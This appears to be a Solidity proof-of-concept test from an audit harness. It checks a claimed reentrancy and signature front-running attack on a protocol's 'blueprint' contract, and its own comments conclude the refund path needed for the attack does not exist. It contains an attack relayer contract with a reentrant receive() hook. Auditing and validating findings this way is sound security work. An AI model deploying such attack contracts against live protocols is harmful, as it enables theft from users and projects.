// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Relayer_9114_L03_r4 {
    address public blueprint;
    address public token;
    bytes32 public projectId;
    bytes32 public requestID;
    uint256 public receiveCount;
    bool public attacking;

    constructor(address _bp) {
        blueprint = _bp;
    }

    function setParams(address _token, bytes32 _projectId, bytes32 _requestID) external {
        token = _token;
        projectId = _projectId;
        requestID = _requestID;
    }

    function attack(bytes memory sig) external payable {
        attacking = true;
        (bool ok, ) = blueprint.call{value: msg.value}(
            abi.encodeWithSignature(
                "updateWorkerDeploymentConfigWithSig(address,bytes32,bytes32,string,bytes)",
                token, projectId, requestID, "config1", sig
            )
        );
        require(ok, "withsig failed");
    }

    receive() external payable {
        receiveCount++;
        if (attacking && receiveCount < 3) {
            blueprint.call(
                abi.encodeWithSignature(
                    "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
                    token, projectId, requestID, "reentrant"
                )
            );
        }
    }
}

contract Exploit_9114_L03_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        mockToken.mint(signer, 1000e18);
        vm.prank(signer);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = bytes32(uint256(0x1234));
        vm.prank(signer);
        bytes32 reqID = blueprint.createAgentWithToken(
            pid, "proposal", address(0), "server", address(mockToken)
        );

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, reqID);

        Relayer_9114_L03_r4 relayer = new Relayer_9114_L03_r4(address(blueprint));
        relayer.setParams(address(mockToken), pid, reqID);
        vm.deal(address(relayer), 5 ether);

        _attacker(address(relayer));
        _victim(signer);
        _protocol(address(blueprint));

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, "config1", "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        (bool ok, ) = address(relayer).call(
            abi.encodeWithSignature("attack(bytes)", sig)
        );

        // The claimed native-ETH refund path does not exist in the code:
        // updateWorkerDeploymentConfigCommon is not payable and issues no ETH refund.
        // Therefore no receive() callback can fire and no reentrancy is possible.
        assertTrue(ok, "attack call failed - no ETH refund path");
        assertGt(relayer.receiveCount(), 0, "no reentrancy occurred - claimed ETH refund path absent");
    }
}
